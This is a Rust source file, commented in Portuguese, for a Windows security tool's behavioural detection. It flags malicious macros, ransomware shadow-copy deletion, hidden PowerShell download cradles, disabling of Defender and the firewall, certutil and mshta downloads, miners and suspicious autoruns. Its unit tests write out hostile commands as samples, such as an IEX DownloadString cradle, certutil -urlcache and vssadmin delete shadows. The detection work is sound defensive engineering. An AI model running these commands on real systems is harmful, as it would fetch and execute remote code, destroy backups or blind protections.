//! Detecção comportamental: regras sobre processos criados (evento 4688 do
//! Windows) e sobre entradas de inicialização automática.
//!
//! Só detecta e avisa — o processo já começou quando o evento chega. As
//! regras miram técnicas que quase nunca aparecem em uso normal; o que é
//! comum em instalador legítimo fica de fora para não virar ruído.

use crate::report::{Finding, Level};

pub struct Proc<'a> {
    /// Caminho do executável novo.
    pub image: &'a str,
    /// Caminho do processo pai (pode vir vazio).
    pub parent: &'a str,
    pub cmdline: &'a str,
}

fn base(path: &str) -> String {
    path.rsplit(['\\', '/']).next().unwrap_or("").trim_matches('"').to_ascii_lowercase()
}

fn has_all(hay: &str, needles: &[&str]) -> bool {
    needles.iter().all(|n| hay.contains(n))
}

fn has_any(hay: &str, needles: &[&str]) -> bool {
    needles.iter().any(|n| hay.contains(n))
}

/// Existe um argumento base64 longo (comando codificado)?
fn long_base64(cmd: &str) -> bool {
    cmd.split_whitespace().any(|t| t.len() >= 80 && t.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'+' || b == b'/' || b == b'='))
}

const OFFICE: &[&str] = &["winword.exe", "excel.exe", "powerpnt.exe", "outlook.exe", "onenote.exe", "mspub.exe", "msaccess.exe", "acrord32.exe", "acrobat.exe", "foxitreader.exe"];
const INTERPRETERS: &[&str] = &["powershell.exe", "pwsh.exe", "cmd.exe", "wscript.exe", "cscript.exe", "mshta.exe", "rundll32.exe", "regsvr32.exe", "bitsadmin.exe", "certutil.exe", "curl.exe", "msiexec.exe"];

pub fn analyze(p: &Proc) -> Vec<Finding> {
    let mut out = Vec::new();
    let img = base(p.image);
    let parent = base(p.parent);
    let cmd = p.cmdline.to_lowercase();
    let detail = format!("{}\npai: {}\n{}", p.image, if p.parent.is_empty() { "?" } else { p.parent }, crate::cmdline::redact(p.cmdline).chars().take(600).collect::<String>());
    let mut add = |level: Level, code: &'static str, title: &str, fix: &str| out.push(Finding::new(level, code, title).detail(detail.clone()).fix(fix));

    if OFFICE.contains(&parent.as_str()) && INTERPRETERS.contains(&img.as_str()) {
        add(Level::High, "comp.documento", "Documento abriu um interpretador de comandos", "É o padrão de macro maliciosa. Se você acabou de abrir um anexo, desconecte a rede e passe uma varredura.");
    }
    if has_all(&cmd, &["vssadmin", "delete", "shadows"]) || has_all(&cmd, &["shadowcopy", "delete"]) || has_all(&cmd, &["wbadmin", "delete", "catalog"]) || has_all(&cmd, &["bcdedit", "recoveryenabled", "no"]) {
        add(Level::Critical, "comp.ransomware", "Apagando cópias de segurança do Windows (passo típico de ransomware)", "Se não foi você: corte a rede agora (mortalbow isolate on) e desligue o PC pelo botão se os arquivos começarem a mudar.");
    }
    if matches!(img.as_str(), "powershell.exe" | "pwsh.exe") {
        let encoded = has_any(&cmd, &[" -enc ", " -encodedcommand ", " -ec ", " -e "]) && long_base64(p.cmdline);
        let hidden_dl = has_any(&cmd, &["-w hidden", "-windowstyle hidden", "-w h ", "-win hidden"]) && has_any(&cmd, &["downloadstring", "downloadfile", "invoke-webrequest", "iwr ", "frombase64string", "invoke-expression", "iex "]);
        if encoded || hidden_dl {
            add(Level::High, "comp.powershell", "PowerShell com comando escondido", "Uso normal raramente esconde a janela e codifica o comando ao mesmo tempo. Investigue o processo pai.");
        }
    }
    if has_all(&cmd, &["set-mppreference", "disablerealtimemonitoring"]) || has_all(&cmd, &["add-mppreference", "exclusion"]) || has_all(&cmd, &["windows defender", "disableantispyware"]) || (has_any(&cmd, &["sc stop", "sc.exe stop", "sc config", "sc delete", "net stop"]) && has_any(&cmd, &["windefend", "mortalbow", "sense", "wdnissvc"])) || has_all(&cmd, &["netsh", "advfirewall", "state", "off"]) {
        add(Level::High, "comp.defesa", "Tentativa de desligar ou cegar a proteção", "Se não foi você, trate como invasão em andamento: corte a rede e confira o Defender e o firewall.");
    }
    let lolbin = (img == "certutil.exe" && has_any(&cmd, &["-urlcache", "/urlcache", "-decode ", "/decode "]))
        || (img == "bitsadmin.exe" && has_any(&cmd, &["/transfer", "/addfile"]))
        || (img == "mshta.exe" && has_any(&cmd, &["http://", "https://", "javascript:", "vbscript:"]))
        || (img == "regsvr32.exe" && has_any(&cmd, &["/i:http", "scrobj.dll"]))
        || (img == "rundll32.exe" && has_any(&cmd, &["javascript:", "http://", "https://"]));
    if lolbin {
        add(Level::High, "comp.lolbin", "Ferramenta do Windows usada para baixar ou executar código", "Técnica comum para burlar antivírus. Investigue de onde veio o comando.");
    }
    if has_any(&cmd, &["stratum+tcp://", "stratum+ssl://", "--donate-level", "--coin=monero", "-o pool."]) || img.starts_with("xmrig") {
        add(Level::High, "comp.minerador", "Programa minerando criptomoeda", "Se não foi você que instalou, encerre o processo e remova o arquivo.");
    }
    if has_all(&cmd, &["sc", "create", "kernel"]) && has_any(&cmd, &["type= kernel", "type=kernel"]) {
        add(Level::Medium, "comp.driver", "Registro manual de driver de kernel", "Instalador legítimo raramente faz isso pela linha de comando. Veja também o alerta do escudo de drivers.");
    }
    out
}

/// Avalia uma entrada de inicialização automática (chave Run etc.).
pub fn check_autorun(name: &str, command: &str) -> Option<Finding> {
    let cmd = command.to_lowercase();
    let exe = cmd.trim_start_matches('"');
    let first = exe.split(['"', ' ']).next().unwrap_or("");
    let why = if has_any(&cmd, &["\\appdata\\local\\temp\\", "\\windows\\temp\\", "\\downloads\\", "\\users\\public\\"]) {
        "aponta para pasta temporária, de downloads ou pública"
    } else if !analyze(&Proc { image: first, parent: "", cmdline: command }).is_empty() {
        "usa técnica de comando escondido ou de download"
    } else if has_any(&base(first), &["wscript.exe", "cscript.exe", "mshta.exe"]) {
        "inicia um script com o Windows"
    } else {
        return None;
    };
    Some(Finding::new(Level::Medium, "hard.inicializacao", format!("Inicialização automática suspeita: {name}")).detail(format!("{command}\nMotivo: {why}.")).fix("Se não reconhece, desative em Gerenciador de Tarefas > Inicializar e investigue o arquivo."))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn codes(image: &str, parent: &str, cmd: &str) -> Vec<&'static str> {
        analyze(&Proc { image, parent, cmdline: cmd }).into_iter().map(|f| f.code).collect()
    }
    const PS: &str = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe";

    #[test]
    fn macro_maliciosa() {
        assert_eq!(codes(PS, "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "powershell -nop"), vec!["comp.documento"]);
        assert!(codes("C:\\Windows\\System32\\cmd.exe", "C:\\Windows\\explorer.exe", "cmd /c dir").is_empty());
    }

    #[test]
    fn ransomware_apagando_copias() {
        for c in ["vssadmin.exe Delete Shadows /All /Quiet", "wmic shadowcopy delete", "wbadmin delete catalog -quiet", "bcdedit /set {default} recoveryenabled No"] {
            assert_eq!(codes("C:\\Windows\\System32\\x.exe", "", c), vec!["comp.ransomware"], "{c}");
        }
        assert!(codes("C:\\Windows\\System32\\vssadmin.exe", "", "vssadmin list shadows").is_empty());
    }

    #[test]
    fn powershell_escondido() {
        let b64 = "A".repeat(120);
        assert_eq!(codes(PS, "", &format!("powershell.exe -NoP -enc {b64}")), vec!["comp.powershell"]);
        assert_eq!(codes(PS, "", "powershell -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://x')"), vec!["comp.powershell"]);
        // Uso normal não alerta.
        assert!(codes(PS, "", "powershell.exe -ExecutionPolicy Bypass -File C:\\scripts\\backup.ps1").is_empty());
        assert!(codes(PS, "", "powershell -e curto").is_empty());
    }

    #[test]
    fn desligar_protecao() {
        assert_eq!(codes(PS, "", "powershell Set-MpPreference -DisableRealtimeMonitoring $true"), vec!["comp.defesa"]);
        assert_eq!(codes("C:\\Windows\\System32\\sc.exe", "", "sc stop MortalBow"), vec!["comp.defesa"]);
        assert_eq!(codes("C:\\Windows\\System32\\netsh.exe", "", "netsh advfirewall set allprofiles state off"), vec!["comp.defesa"]);
        assert!(codes("C:\\Windows\\System32\\sc.exe", "", "sc stop Spooler").is_empty());
    }

    #[test]
    fn ferramentas_do_windows_e_minerador() {
        assert_eq!(codes("C:\\Windows\\System32\\certutil.exe", "", "certutil -urlcache -split -f http://x/a.exe a.exe"), vec!["comp.lolbin"]);
        assert_eq!(codes("C:\\Windows\\System32\\mshta.exe", "", "mshta https://x/a.hta"), vec!["comp.lolbin"]);
        assert!(codes("C:\\Windows\\System32\\certutil.exe", "", "certutil -hashfile a.iso SHA256").is_empty());
        assert_eq!(codes("C:\\Users\\x\\AppData\\Roaming\\svc.exe", "", "svc.exe -o stratum+tcp://pool.example:3333 -u carteira"), vec!["comp.minerador"]);
        assert_eq!(codes("C:\\Windows\\System32\\sc.exe", "", "sc create Blackout type= kernel binPath= C:\\x\\Blackout.sys"), vec!["comp.driver"]);
    }

    #[test]
    fn programas_comuns_nao_alertam() {
        for (img, cmd) in [
            ("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "chrome.exe --type=renderer"),
            ("C:\\Windows\\System32\\msiexec.exe", "msiexec /i setup.msi /qn"),
            ("C:\\Windows\\System32\\rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL"),
            ("C:\\Windows\\System32\\regsvr32.exe", "regsvr32 /s biblioteca.dll"),
            ("C:\\Users\\x\\.cargo\\bin\\cargo.exe", "cargo build --release"),
        ] {
            assert!(codes(img, "C:\\Windows\\explorer.exe", cmd).is_empty(), "{cmd}");
        }
    }

    #[test]
    fn inicializacao_automatica() {
        assert!(check_autorun("OneDrive", "\"C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe\" /background").is_none());
        assert!(check_autorun("x", "C:\\Users\\v\\AppData\\Local\\Temp\\a.exe").is_some());
        assert!(check_autorun("y", "wscript.exe C:\\ProgramData\\a.vbs").is_some());
        assert!(check_autorun("z", "mshta.exe https://x/a.hta").is_some());
    }
}
